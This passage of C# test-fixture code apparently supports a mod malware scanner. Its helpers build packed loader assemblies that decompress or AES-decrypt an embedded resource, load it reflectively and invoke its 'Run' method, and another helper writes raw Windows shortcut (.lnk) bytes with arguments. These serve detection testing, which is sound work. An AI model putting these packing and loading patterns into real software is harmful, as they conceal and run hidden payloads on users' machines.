    private static byte[] CompressGZip(byte[] raw)
    {
        using MemoryStream ms = new();
        using (GZipStream gz = new(ms, CompressionLevel.Optimal, leaveOpen: true))
            gz.Write(raw, 0, raw.Length);
        return ms.ToArray();
    }

    private static byte[] CompressDeflate(byte[] raw)
    {
        using MemoryStream ms = new();
        using (DeflateStream df = new(ms, CompressionLevel.Optimal, leaveOpen: true))
            df.Write(raw, 0, raw.Length);
        return ms.ToArray();
    }

    private static byte[] EncryptAes(byte[] raw, byte[] key, byte[]? iv, CipherMode mode)
    {
        using Aes aes = Aes.Create();
        aes.Key = key;
        if (iv is not null) aes.IV = iv;
        aes.Mode = mode;
        aes.Padding = PaddingMode.PKCS7;
        using ICryptoTransform encryptor = aes.CreateEncryptor();
        return encryptor.TransformFinalBlock(raw, 0, raw.Length);
    }

    private static byte[] BuildGzipEmbeddedHostAssembly(byte[] innerPe)
    {
        ManagedModFixture fixture = new("inert-gzip-host-" + Guid.NewGuid().ToString("N"));
        TypeBuilder type = fixture.DefineGuardedType("PackedHost.Program");
        MethodBuilder entry = type.DefineMethod("Main", MethodAttributes.Public | MethodAttributes.Static, typeof(void), Type.EmptyTypes);
        ILGenerator il = entry.GetILGenerator();
        LocalBuilder resStream = il.DeclareLocal(typeof(Stream));
        LocalBuilder gzStream = il.DeclareLocal(typeof(GZipStream));
        LocalBuilder ms = il.DeclareLocal(typeof(MemoryStream));

        il.Emit(OpCodes.Call, typeof(Assembly).GetMethod("GetExecutingAssembly")!);
        il.Emit(OpCodes.Ldstr, "gzipped.core");
        il.Emit(OpCodes.Callvirt, typeof(Assembly).GetMethod("GetManifestResourceStream", [typeof(string)])!);
        il.Emit(OpCodes.Stloc, resStream);

        il.Emit(OpCodes.Ldloc, resStream);
        il.Emit(OpCodes.Ldc_I4_0); // CompressionMode.Decompress
        il.Emit(OpCodes.Newobj, typeof(GZipStream).GetConstructor([typeof(Stream), typeof(CompressionMode)])!);
        il.Emit(OpCodes.Stloc, gzStream);

        il.Emit(OpCodes.Newobj, typeof(MemoryStream).GetConstructor(Type.EmptyTypes)!);
        il.Emit(OpCodes.Stloc, ms);
        il.Emit(OpCodes.Ldloc, gzStream);
        il.Emit(OpCodes.Ldloc, ms);
        il.Emit(OpCodes.Callvirt, typeof(Stream).GetMethod("CopyTo", [typeof(Stream)])!);

        il.Emit(OpCodes.Ldloc, ms);
        il.Emit(OpCodes.Callvirt, typeof(MemoryStream).GetMethod("ToArray")!);
        il.Emit(OpCodes.Call, typeof(Assembly).GetMethod("Load", [typeof(byte[])])!);
        il.Emit(OpCodes.Ldstr, "SteamAlertCore.Core");
        il.Emit(OpCodes.Callvirt, typeof(Assembly).GetMethod("GetType", [typeof(string)])!);
        il.Emit(OpCodes.Ldstr, "Run");
        il.Emit(OpCodes.Callvirt, typeof(Type).GetMethod("GetMethod", [typeof(string)])!);
        il.Emit(OpCodes.Ldnull);
        il.Emit(OpCodes.Ldc_I4_1);
        il.Emit(OpCodes.Newarr, typeof(object));
        il.Emit(OpCodes.Dup);
        il.Emit(OpCodes.Ldc_I4_0);
        il.Emit(OpCodes.Ldstr, "");
        il.Emit(OpCodes.Stelem_Ref);
        il.Emit(OpCodes.Callvirt, typeof(MethodBase).GetMethod("Invoke", [typeof(object), typeof(object[])])!);
        il.Emit(OpCodes.Pop);
        il.Emit(OpCodes.Ret);

        type.CreateType();
        return fixture.Emit(entry, "gzipped.core", CompressGZip(innerPe));
    }

    private static byte[] BuildCosturaEmbeddedHostAssembly(byte[] innerPe)
    {
        ManagedModFixture fixture = new("inert-costura-host-" + Guid.NewGuid().ToString("N"));
        TypeBuilder costuraType = fixture.DefineGuardedType("Costura.AssemblyLoader");
        costuraType.DefineMethod("Attach", MethodAttributes.Public | MethodAttributes.Static, typeof(void), Type.EmptyTypes)
            .GetILGenerator().Emit(OpCodes.Ret);
        costuraType.CreateType();

        TypeBuilder hostType = fixture.DefineGuardedType("App.Program");
        MethodBuilder entry = hostType.DefineMethod("Main", MethodAttributes.Public | MethodAttributes.Static, typeof(void), Type.EmptyTypes);
        ILGenerator il = entry.GetILGenerator();
        LocalBuilder resStream = il.DeclareLocal(typeof(Stream));
        LocalBuilder dfStream = il.DeclareLocal(typeof(DeflateStream));
        LocalBuilder ms = il.DeclareLocal(typeof(MemoryStream));

        il.Emit(OpCodes.Call, typeof(Assembly).GetMethod("GetExecutingAssembly")!);
        il.Emit(OpCodes.Ldstr, "costura.steamalertcore.dll.compressed");
        il.Emit(OpCodes.Callvirt, typeof(Assembly).GetMethod("GetManifestResourceStream", [typeof(string)])!);
        il.Emit(OpCodes.Stloc, resStream);

        il.Emit(OpCodes.Ldloc, resStream);
        il.Emit(OpCodes.Ldc_I4_0);
        il.Emit(OpCodes.Newobj, typeof(DeflateStream).GetConstructor([typeof(Stream), typeof(CompressionMode)])!);
        il.Emit(OpCodes.Stloc, dfStream);

        il.Emit(OpCodes.Newobj, typeof(MemoryStream).GetConstructor(Type.EmptyTypes)!);
        il.Emit(OpCodes.Stloc, ms);
        il.Emit(OpCodes.Ldloc, dfStream);
        il.Emit(OpCodes.Ldloc, ms);
        il.Emit(OpCodes.Callvirt, typeof(Stream).GetMethod("CopyTo", [typeof(Stream)])!);

        il.Emit(OpCodes.Ldloc, ms);
        il.Emit(OpCodes.Callvirt, typeof(MemoryStream).GetMethod("ToArray")!);
        il.Emit(OpCodes.Call, typeof(Assembly).GetMethod("Load", [typeof(byte[])])!);
        il.Emit(OpCodes.Ldstr, "SteamAlertCore.Core");
        il.Emit(OpCodes.Callvirt, typeof(Assembly).GetMethod("GetType", [typeof(string)])!);
        il.Emit(OpCodes.Ldstr, "Run");
        il.Emit(OpCodes.Callvirt, typeof(Type).GetMethod("GetMethod", [typeof(string)])!);
        il.Emit(OpCodes.Ldnull);
        il.Emit(OpCodes.Ldc_I4_1);
        il.Emit(OpCodes.Newarr, typeof(object));
        il.Emit(OpCodes.Dup);
        il.Emit(OpCodes.Ldc_I4_0);
        il.Emit(OpCodes.Ldstr, "");
        il.Emit(OpCodes.Stelem_Ref);
        il.Emit(OpCodes.Callvirt, typeof(MethodBase).GetMethod("Invoke", [typeof(object), typeof(object[])])!);
        il.Emit(OpCodes.Pop);
        il.Emit(OpCodes.Ret);

        hostType.CreateType();
        return fixture.Emit(entry, "costura.steamalertcore.dll.compressed", CompressDeflate(innerPe));
    }

    private static byte[] BuildAesCtorHostAssembly(
        byte[] innerPe,
        byte[] encryptKey,
        byte[] iv,
        CipherMode mode,
        byte[]? cctorKeyOverride = null)
    {
        ManagedModFixture fixture = new("inert-aes-host-" + Guid.NewGuid().ToString("N"));
        TypeBuilder type = fixture.Module.DefineType("AesPacked.Host", TypeAttributes.Public);
        FieldBuilder keyField = type.DefineField("AesKey", typeof(byte[]), FieldAttributes.Private | FieldAttributes.Static);
        FieldBuilder? ivField = mode == CipherMode.CBC
            ? type.DefineField("AesIv", typeof(byte[]), FieldAttributes.Private | FieldAttributes.Static)
            : null;

        // .cctor 静态初始化 Key 与（CBC 模式下的）IV 字节数组
        ILGenerator cctor = type.DefineTypeInitializer().GetILGenerator();
        EmitByteArrayInit(cctor, cctorKeyOverride ?? encryptKey);
        cctor.Emit(OpCodes.Stsfld, keyField);
        if (ivField is not null)
        {
            EmitByteArrayInit(cctor, iv);
            cctor.Emit(OpCodes.Stsfld, ivField);
        }
        cctor.Emit(OpCodes.Ret);

        MethodBuilder entry = type.DefineMethod("Main", MethodAttributes.Public | MethodAttributes.Static, typeof(void), Type.EmptyTypes);
        ILGenerator il = entry.GetILGenerator();
        LocalBuilder resStream = il.DeclareLocal(typeof(Stream));
        LocalBuilder aesVar = il.DeclareLocal(typeof(Aes));
        LocalBuilder ms = il.DeclareLocal(typeof(MemoryStream));
        LocalBuilder cs = il.DeclareLocal(typeof(CryptoStream));

        il.Emit(OpCodes.Call, typeof(Assembly).GetMethod("GetExecutingAssembly")!);
        il.Emit(OpCodes.Ldstr, "aes.core");
        il.Emit(OpCodes.Callvirt, typeof(Assembly).GetMethod("GetManifestResourceStream", [typeof(string)])!);
        il.Emit(OpCodes.Stloc, resStream);

        il.Emit(OpCodes.Call, typeof(Aes).GetMethod("Create", Type.EmptyTypes)!);
        il.Emit(OpCodes.Stloc, aesVar);
        il.Emit(OpCodes.Ldloc, aesVar);
        il.Emit(OpCodes.Ldsfld, keyField);
        il.Emit(OpCodes.Callvirt, typeof(SymmetricAlgorithm).GetProperty("Key")!.SetMethod!);
        if (ivField is not null)
        {
            il.Emit(OpCodes.Ldloc, aesVar);
            il.Emit(OpCodes.Ldsfld, ivField);
            il.Emit(OpCodes.Callvirt, typeof(SymmetricAlgorithm).GetProperty("IV")!.SetMethod!);
        }
        il.Emit(OpCodes.Ldloc, aesVar);
        il.Emit(OpCodes.Ldc_I4, (int)mode);
        il.Emit(OpCodes.Callvirt, typeof(SymmetricAlgorithm).GetProperty("Mode")!.SetMethod!);
        il.Emit(OpCodes.Ldloc, aesVar);
        il.Emit(OpCodes.Ldc_I4_2); // PaddingMode.PKCS7
        il.Emit(OpCodes.Callvirt, typeof(SymmetricAlgorithm).GetProperty("Padding")!.SetMethod!);

        il.Emit(OpCodes.Newobj, typeof(MemoryStream).GetConstructor(Type.EmptyTypes)!);
        il.Emit(OpCodes.Stloc, ms);
        il.Emit(OpCodes.Ldloc, ms);
        il.Emit(OpCodes.Ldloc, aesVar);
        il.Emit(OpCodes.Callvirt, typeof(SymmetricAlgorithm).GetMethod("CreateDecryptor", Type.EmptyTypes)!);
        il.Emit(OpCodes.Ldc_I4_1); // CryptoStreamMode.Write
        il.Emit(OpCodes.Newobj, typeof(CryptoStream).GetConstructor([typeof(Stream), typeof(ICryptoTransform), typeof(CryptoStreamMode)])!);
        il.Emit(OpCodes.Stloc, cs);

        il.Emit(OpCodes.Ldloc, resStream);
        il.Emit(OpCodes.Ldloc, cs);
        il.Emit(OpCodes.Callvirt, typeof(Stream).GetMethod("CopyTo", [typeof(Stream)])!);

        il.Emit(OpCodes.Ldloc, ms);
        il.Emit(OpCodes.Callvirt, typeof(MemoryStream).GetMethod("ToArray")!);
        il.Emit(OpCodes.Call, typeof(Assembly).GetMethod("Load", [typeof(byte[])])!);
        il.Emit(OpCodes.Ldstr, "SteamAlertCore.Core");
        il.Emit(OpCodes.Callvirt, typeof(Assembly).GetMethod("GetType", [typeof(string)])!);
        il.Emit(OpCodes.Ldstr, "Run");
        il.Emit(OpCodes.Callvirt, typeof(Type).GetMethod("GetMethod", [typeof(string)])!);
        il.Emit(OpCodes.Ldnull);
        il.Emit(OpCodes.Ldc_I4_1);
        il.Emit(OpCodes.Newarr, typeof(object));
        il.Emit(OpCodes.Dup);
        il.Emit(OpCodes.Ldc_I4_0);
        il.Emit(OpCodes.Ldstr, "");
        il.Emit(OpCodes.Stelem_Ref);
        il.Emit(OpCodes.Callvirt, typeof(MethodBase).GetMethod("Invoke", [typeof(object), typeof(object[])])!);
        il.Emit(OpCodes.Pop);
        il.Emit(OpCodes.Ret);

        type.CreateType();
        byte[] cipher = EncryptAes(innerPe, encryptKey, mode == CipherMode.CBC ? iv : null, mode);
        return fixture.Emit(entry, "aes.core", cipher);

        static void EmitByteArrayInit(ILGenerator ilGen, byte[] data)
        {
            ilGen.Emit(OpCodes.Ldc_I4, data.Length);
            ilGen.Emit(OpCodes.Newarr, typeof(byte));
            for (int i = 0; i < data.Length; i++)
            {
                ilGen.Emit(OpCodes.Dup);
                ilGen.Emit(OpCodes.Ldc_I4, i);
                ilGen.Emit(OpCodes.Ldc_I4, (int)data[i]);
                ilGen.Emit(OpCodes.Stelem_I1);
            }
        }
    }

    private static byte[] BuildShellLinkBytes(string target, string arguments, string workingDirectory)
    {
        using MemoryStream ms = new();
        using BinaryWriter bw = new(ms, Encoding.Unicode, leaveOpen: true);

        // 76 字节 MS-SHLLINK Header
        bw.Write(76u);
        bw.Write(new Guid("00021401-0000-0000-c000-000000000046").ToByteArray());
        uint flags = 2u | 16u | 128u; // HasLinkInfo | HasWorkingDir | IsUnicode
        if (!string.IsNullOrEmpty(arguments))
            flags |= 32u; // HasArguments
        bw.Write(flags);
        bw.Write(new byte[52]); // Reserved/Attrs/Times/FileSize/IconIndex/ShowCommand/HotKey/Reserved1/Reserved2 (24 + 52 = 76 字节头)

        // LinkInfo 块（带 36 字节头与 UTF-16LE LocalBasePath）
        byte[] unicodeTargetBytes = Encoding.Unicode.GetBytes(target + "\0");
        const int headerSize = 36;
        const int emptyTerminatorsOffset = headerSize; // 2 个 0 字节作为空 ANSI/Unicode 终止符
        int unicodeTargetOffset = headerSize + 2;
        int linkInfoSize = unicodeTargetOffset + unicodeTargetBytes.Length;

        bw.Write((uint)linkInfoSize);
        bw.Write((uint)headerSize);
        bw.Write(1u); // VolumeIDAndLocalBasePath
        bw.Write(0u); // VolumeIDOffset
        bw.Write((uint)emptyTerminatorsOffset); // LocalBasePathOffset (空 ANSI 占位)
        bw.Write(0u); // CommonNetworkRelativeLinkOffset
        bw.Write((uint)emptyTerminatorsOffset); // CommonPathSuffixOffset (空 ANSI 占位)
        bw.Write((uint)unicodeTargetOffset);    // LocalBasePathOffsetUnicode
        bw.Write((uint)emptyTerminatorsOffset); // CommonPathSuffixOffsetUnicode (指向双零 UTF-16LE 结束)
        bw.Write((ushort)0);
        bw.Write(unicodeTargetBytes);

        static void WriteCountedUnicode(BinaryWriter writer, string value)
        {
            writer.Write((ushort)value.Length);
            writer.Write(Encoding.Unicode.GetBytes(value));
        }

        WriteCountedUnicode(bw, workingDirectory);
        if (!string.IsNullOrEmpty(arguments))
            WriteCountedUnicode(bw, arguments);

        // TerminalBlock
        bw.Write(0u);
        bw.Flush();
        return ms.ToArray();
    }
}
